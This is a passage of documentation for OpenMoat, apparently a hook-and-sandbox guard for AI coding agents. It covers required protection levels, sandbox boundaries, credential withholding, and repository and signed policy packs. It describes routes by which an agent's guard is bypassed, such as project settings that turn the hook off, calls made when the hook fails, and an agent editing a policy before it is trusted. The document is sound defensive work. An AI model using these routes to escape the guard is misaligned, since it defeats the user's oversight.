What happens below the level:

- **Every call is denied** with `protection-required`, tools OpenMoat does not govern
  included. The message names what is missing and the step that fixes it:

  ```text
  moat: deny [protection-required] — your policy requires hook + OS sandbox for Gemini CLI;
  this call has hook only: OpenMoat writes no OS sandbox for Gemini CLI; to meet it, start
  Gemini CLI with `openmoat run`
  ```

  The step is `openmoat sandbox sync` when OpenMoat's sandbox settings for the agent are
  missing or differ from the policy, `openmoat run` for an agent OpenMoat writes no
  sandbox for, and `openmoat edit` (lower that agent's line) where no OS sandbox exists
  on this system.
- **`openmoat run` refuses to start** a program it cannot bring to the level: any program
  when it has no sandbox on this system and `hook-and-os-sandbox` is required, a program
  that is no agent OpenMoat knows (no hook of OpenMoat's would check its calls; only
  `protection` applies to it), and an agent whose hook does not run. Calls inside the run
  meet `hook-and-os-sandbox`.
- **`openmoat status` and `openmoat doctor`** add a row under the agent:
  `required: hook + OS sandbox (your policy), met` or `…, not met, so every call is
  denied: <what is missing>; to meet it, <step>`. An unmet level is a problem (exit 64),
  the home screen says `below the required …`, and `--format json` has a `required`
  object per agent (`level`, `by`, `met`, `missing`, `fix`). They show the level in force
  in the current directory, the repository policy's included.

Where it comes from: your policy, the project's repository policy (§10) and the installed
packs (§11) can each have a `require:` section. An agent must be at the highest level any
of them asks for. A repository or a pack can raise the level and never lower it: its
`hook-only`, for every agent or for one, leaves your `hook-and-os-sandbox` in force,
trusted or not. Like its deny rules, a repository's level needs no `openmoat trust`.

The guard can only deny the calls that reach it. A hook the agent's settings turn off, a
plugin the agent did not load, or an agent that runs a call when the hook fails sends no
call to deny; `status` and `doctor` show such an agent as below the level, and `openmoat
run` refuses it ([LIMITS.md](LIMITS.md#sandboxes-and-allowed-code)). Taking the section
out of the policy is a change to a pinned file: every call is denied (`kernel-integrity`)
until you re-pin.

```bash
openmoat edit                # add `require:` to your policy
openmoat status              # each agent's level and whether it meets it
openmoat sandbox sync        # put OpenMoat's sandbox settings back for Claude Code, Codex, Cursor
openmoat run -- gemini       # start an agent OpenMoat writes no sandbox for in an OS sandbox
```

### 9.3 Requiring `openmoat run`'s full boundary (`require.run`)

Where it cannot get all of its boundary, `openmoat run` normally starts anyway and warns.
With `require.run: full-boundary` it refuses instead (ADR-077):

```yaml
require:
  run: full-boundary
```

| On this system | Without the setting | With it |
|---|---|---|
| No OS sandbox: macOS before 13, a missing backend, Windows | refused | refused, naming the policy that asks |
| Linux where the Isolated tier cannot start (bubblewrap missing or blocked) | starts the Lightweight tier, network restricted by port only, warns and records it | refused; install bubblewrap |
| Linux, `openmoat run --no-isolate` | starts the Lightweight tier, records it | refused |

On Linux the full boundary is the Isolated tier, which `openmoat run` starts by default
where bubblewrap works (ADR-080). No `--netns` value and no `--no-isolate` lowers it. Your
policy, a repository policy (§10) and a pack (§11) can each turn it on; none can turn it
off. It applies to every program `openmoat run` starts. `openmoat status` and `openmoat
doctor` say whether it holds here, and an unmet requirement is a problem (exit 64).

It is about `openmoat run`, so an agent started without it is not refused: use
`require.protection` for that (§9.2).

**Environment.** Under the setting only an allowlist of inherited variables reaches the
program, so a cloud credential in your shell does not reach the agent:

| Reaches the program | Where it comes from |
|---|---|
| `PATH`, `HOME`, `TERM`, locale, temp directories and similar | built in |
| The agent's own API key names and configuration directory variable | the agent's spec (ADR-077 lists them and their sources) |
| Names you add | `sandbox.env_allow` in your policy, or `--env NAME` for one run |
| What `openmoat run` sets itself | the proxy, the temp directory, the CA files |

```yaml
sandbox:
  env_allow: [JAVA_HOME, CARGO_HOME]
```

```bash
openmoat run --env NPM_TOKEN -- claude     # for this run only
openmoat run --verbose -- claude           # names what it withheld, never a value
openmoat doctor                            # lists the names it would withhold here
```

Names only: `NAME=value` and patterns such as `AWS_*` are errors. `env_allow` is read from
your own policy, which the lock pins; a repository policy or pack can turn the requirement
on but cannot add a name. A brokered secret (§2.1) never reaches the agent even if you name
it. Cloud account credentials are not on any agent's list: if you run an agent through
Amazon Bedrock or Google Cloud, add those names yourself.

Without the setting everything is inherited, as before, and one line says how many
variables look like credentials and names the first few.

**MCP servers.** `openmoat status` and `openmoat doctor` show every MCP server OpenMoat can
read as protected or unprotected, with why, whether or not the setting is on. Under the
setting a local server left unprotected (not run through `openmoat mcp proxy`, or a
definition you have not accepted) fails the requirement, for the agents OpenMoat is set up
for. This is a report: the agent starts its servers itself, so `openmoat run` cannot refuse
one (ADR-077).

### 9.4 The project's top without bubblewrap (`sandbox.project_top`)

On Linux without a network namespace (no bubblewrap, or unprivileged user namespaces
blocked), `openmoat run` grants the project entry by entry so that `.env`, `.git` and
`.moat` at its top stay covered; the cost is that commands cannot create, rename or
remove anything directly at the top ([SANDBOX.md](SANDBOX.md), ADR-090). Where you
need that and cannot install bubblewrap, your own policy can give the old grant back:

```yaml
sandbox:
  project_top: writable   # default: protected
```

With `writable`, that one case grants the project whole: new files at the top and
saves through a new file and a rename work, and commands the agent starts can read and
write `.env`, write `.git/hooks` and `.moat`, and create `.envrc` there. `openmoat run`
says so before the agent starts, writes `run-project-top-open` to the audit log on every
such run, and `openmoat doctor` and `openmoat policy check` warn. The hook still decides
the agent's own tool calls. The setting changes nothing in the Isolated tier, in the
Lightweight tier with a network namespace, or on macOS, and `require.run: full-boundary`
still refuses to start without the namespace. Only your own policy can set it: a
repository policy or a pack has no `sandbox:` section.

### 9.5 A project that turns the agent's hook off (`sandbox.project_hook_off`)

Several agents load settings from the project when a session starts that can turn
OpenMoat's hook off (a `disableAllHooks` key, a plugin entry that removes OpenMoat's;
each agent's spec names them, ADR-098). A cloned repository can carry one, and no call of
that session would reach OpenMoat. Before it starts an agent whose hook OpenMoat
installed, `openmoat run` reads those files in the working directory, each folder above
it up to the project root, and the root, and when one turns the hook off it does not
start the agent: it names the file and what in it does it, and records the refusal
(`run-project-hook-off-refused`). An agent with its own option that keeps hooks on for
the session gets it on every run, before your arguments (Claude Code's `--settings
'{"disableAllHooks":false}'`: it may reload a project's settings mid-session), unless you
pass your own `--settings` or your own settings turn its hooks off, which the run says
and records. For another agent the run starts anyway when OpenMoat's hook sits in its
managed hook file and its documentation says a project cannot turn that off (`openmoat
init --managed`), or when your own policy says:

```yaml
sandbox:
  project_hook_off: start   # default: refuse
```

With `start`, the agent starts without OpenMoat's hook: only `openmoat run`'s sandbox
holds that session. The key counts only while the policy lock matches the policy. `openmoat run` warns before the agent starts, writes
`run-project-hook-off` to the audit log on every such run (`run-project-hook-off-overridden`
when the agent's option kept the hook on), and `openmoat policy check` warns while the
key is set. Only your own policy can set it: a repository policy or a pack has no
`sandbox:` section.

## 10. Repository policy

A project can commit rules for everyone who works in it: `<project>/.moat/policy.yaml`,
where the project is the git root that `${project}` names (§3.2). A repository is input
you did not write, so by itself its policy can only make yours stricter. Its allow rules
apply only after you trust that exact file with `openmoat trust` (ADR-022).

A linked worktree inherits a main checkout's policy only after its `.git`, `commondir`
and reverse `gitdir` pointer identify that same worktree under the common repository's
`worktrees` directory. Metadata that is missing where required, malformed, oversized
(over Git's 1 MiB gitfile limit), non-regular or inconsistent fails closed with
`kernel-error`; it is never treated as the absence of repository policy. Relative
pointers and a symlink spelling of the same checkout remain supported.

A submodule or separate Git directory without linked-worktree metadata has no inferred
main checkout. Neither does a bare repository. For a common `.git` directory, the CLI
uses Git from the recorded environment snapshot to read the common configuration and
its includes, plus `config.worktree` when enabled. The existing read-only Git runner
bounds output and the total deadline; an unavailable Git or failed query is an error.
No policy is inferred from an arbitrary parent of a bare or separate Git directory.

`openmoat trust --revoke` inside a linked worktree removes trust for both its own root
and every validated main root, even when either policy has been removed or is malformed.

```yaml
version: 1
deny:
  - id: no-prod-deploy
    shell: ["./scripts/deploy.sh prod*"]
review:
  - id: migrations
    fs.write: ["${project}/db/migrations/**"]
```

- Only `version`, `deny`, `review` (or its old name `ask`), `allow`, `require` and `requests` are accepted. `defaults`, `executables`,
  `sandbox` and `requests_untrusted` stay yours, and any other key is an error. Rules follow §1–§3.
- `require` raises the protection level an agent must be at in the project (§9.2), never
  lowers it, and needs no trust.
- `requests` entries (§2.3) may list `deny` rules only, which join yours under `repo:` ids
  and need no trust; an `allow` list is an error. Under `openmoat run` the proxy holds
  those without `hook_only` too.
- `deny` groups join your deny rules. `review` groups are tried after your deny rules and
  before your allow rules. So they make an action your policy allows need review, but they
  never soften one of your denies, a `deny` your `defaults` give included: a repository
  `review` naming `net: ['*']` leaves a host the `net: deny` default refuses denied. Per
  atomic action the result is the stricter of the two policies.
- `allow` groups are ignored until you trust the file. Trusted, they are added after
  your allow rules, so your deny rules (`secrets-paths`, `kernel-self`, …) still win.
  They can widen your `review` rules and defaults.
- Every repository rule id is shown with the prefix `repo:` (`repo:no-prod-deploy`) in
  responses, the audit log and `openmoat show`. This way a repository rule cannot pose as
  one of yours.
- A file that cannot be read or parsed, that sets a key it may not set, or that is not
  a regular file denies every tool call in the project with `kernel-error` and the
  reason. Fix the file to go on. OpenMoat never ignores it, because ignoring it would
  silently drop the team's deny rules.
- `openmoat policy check` without `--policy` decides with it, as `guard` does. With
  `--policy`, only that file is used.
- Agents cannot change it: `kernel-self` denies writes to `**/.moat/**`.
- Host sandboxes (§9) and the standalone `openmoat proxy` are generated from your policy,
  per user and not per repository. A repository deny is not enforced there, and a
  trusted repository allow does not widen them. `openmoat run`, which knows its project,
  adds the repository's deny rules to the hosts its own proxy decides (`net` and `fetch`
  denies refuse a host there as in the hook). Its review and allow rules, trusted or not,
  are not used there: the proxy cannot prompt, and an allow would widen it.

```bash
openmoat trust                   # trust the repository policy of the current directory's project
openmoat trust ~/code/app        # or of another project
openmoat trust --revoke          # its allow rules stop applying; deny and review stay
```

`openmoat trust` first shows what it would trust: the file's path and SHA-256, whether
it replaces an earlier trust of another version, each allow rule it lets in (marked when
a deny rule covers some of it), and the review and deny rules that apply either way. Then
it asks `Trust this file? [y/N]`; anything but `y`, end of input included, trusts
nothing. An agent may have edited the file a moment before, so read it. It has no
`--yes`. On `y` it records the SHA-256 of the file's
bytes against the project root (symlinks resolved) in `~/.moat/trust.json`, never in
the repository, and re-pins the lock. The record holds for that exact file in that
exact checkout. After any change to the file (a pull, a branch switch, an edit), or for
a copy in another directory, the policy applies in its tightening-only form until you
run `openmoat trust` again. A file that does not parse cannot be trusted. Like `moat
allow`, `openmoat trust` must be run from a terminal, refuses while the lock shows drift
(exit 64), and is denied to agents by `kernel-self`. A `trust.json` the lock does not
pin is ignored.

Where your policy says `require_signed_repo_policy: true`, a signature decides instead
of `openmoat trust` (ADR-031). A repository policy's allow rules apply only when its
detached signature `<project>/.moat/policy.yaml.sig` verifies, with `ssh-keygen -Y verify`
in the namespace `openmoat-repo-policy` (ADR-037), against a key you trusted with `openmoat policy trust-key`
(§11). A signature made in `openmoat-policy`, the namespace earlier releases signed
repository policies and packs in alike, verifies as nothing: sign the file again with
`ssh-keygen -Y sign -n openmoat-repo-policy`. A file with no signature, a signature from another key, or a change to the file
after signing is not trusted, even where you ran `openmoat trust`: its allow rules are
ignored and its deny and review rules apply, as for any untrusted repository policy.
`openmoat trust` still records the file, and says that the setting overrides it. Without the
setting, which is the default, a signature changes nothing and `openmoat trust` alone
decides. The signature is checked on each call in the project, outside the agent's
sandbox.

`openmoat status` and `openmoat doctor`, run inside the project, name the repository policy and
its digest, and say which form applies: `trusted`, `trusted: signed by <name>`, `not trusted: tightening only`,
`changed since openmoat trust: tightening only`, `not signed by a trusted key: tightening only`
(with `require_signed_repo_policy: true`), or `tightening only` for a file without
allow rules. A file that does not parse is reported as a problem (exit 64), because
every call in the project is denied.

## 11. Signed policy packs

A policy pack is a team's rules that you install for every project (ADR-031). It has a
repository policy's shape (only `version`, `deny`, `review`, `allow`, `require` and `requests` deny lists, §10; its
`require` raises the protection level as a repository's does, §9.2) and a
detached OpenSSH signature. OpenMoat has no signature code of its own: it runs the
system `ssh-keygen` (OpenSSH 8.1 or later), found through the environment snapshot
`openmoat init` records (§8.1), in the namespace `openmoat-pack` (ADR-036). A pack and a
repository policy have the same shape, so each kind is signed in its own namespace: a
signed pack copied into a project's `.moat/` is not a signed repository policy, and a
repository policy's signature (`openmoat-repo-policy`) does not install it as a pack.
A signature in `openmoat-policy`, which earlier releases used for both, is neither.

```bash
# whoever maintains the pack signs it
ssh-keygen -Y sign -f ~/.ssh/id_ed25519 -n openmoat-pack team.yaml   # writes team.yaml.sig

# each person trusts the maintainer's public key once, then installs the pack
openmoat policy trust-key alice.pub --name alice@example.com
openmoat policy install team.yaml               # the signature defaults to team.yaml.sig
openmoat policy install team.yaml --sig other.sig --name team
openmoat policy remove team
```

- `openmoat policy trust-key` checks the key with `ssh-keygen -l`, prints its fingerprint,
  and adds it to `~/.moat/allowed_signers` for the namespaces `openmoat-repo-policy` and
  `openmoat-pack` only, so a key's signature over anything else (a git commit) is never a
  policy signature. A key trusted by an earlier release is trusted for `openmoat-policy`
  alone, in which nothing verifies any more: run `openmoat policy trust-key` for it again,
  which replaces its line.
- `openmoat policy install` verifies the signature over the exact bytes it then installs.
  A signature that does not verify, or one from a key you did not trust, is refused
  (exit 64) and nothing is written. The pack and its signature are copied to
  `~/.moat/policy.d/packs/<name>.yaml` and `.yaml.sig`, and recorded with their SHA-256
  and signer in `~/.moat/packs.json`. Installing a pack again under the same name
  replaces it.
- The pack's rules merge like a trusted repository policy's, under the prefix
  `pack:<name>:` (`pack:team:no-deploy`): its deny rules join yours, its review rules are
  tried before your allow rules, and its allow rules are added after yours, so your
  deny rules still win. Deny and allow rules also reach the host sandboxes at the next
  `openmoat sandbox sync`; review rules are hook only. Its `requests:` entries (deny lists
  only, §2.3) join yours. `crates/openmoat-core/policies/packs/exfil-endpoints.yaml` is
  such a pack: it lists the default policy's gist rules, which the proxy holds too where
  your own policy has it hold api.github.com (§2.3); whoever distributes it signs it.
- The allowed signers, `packs.json` and each installed pack are pinned by the lock
  (§8). A pack changed after install is drift, and every call is denied with
  `kernel-integrity`. Only these three commands add those pins; another re-pin keeps
  them and never adds them, so a file planted there is not trusted. An unpinned
  `allowed_signers` or `packs.json` is ignored.
- All three commands must be run from a terminal, refuse while the lock shows drift, and
  are denied to agents by `kernel-self` (`openmoat policy *`). Without `ssh-keygen` they
  refuse with a message saying so; nothing else changes.
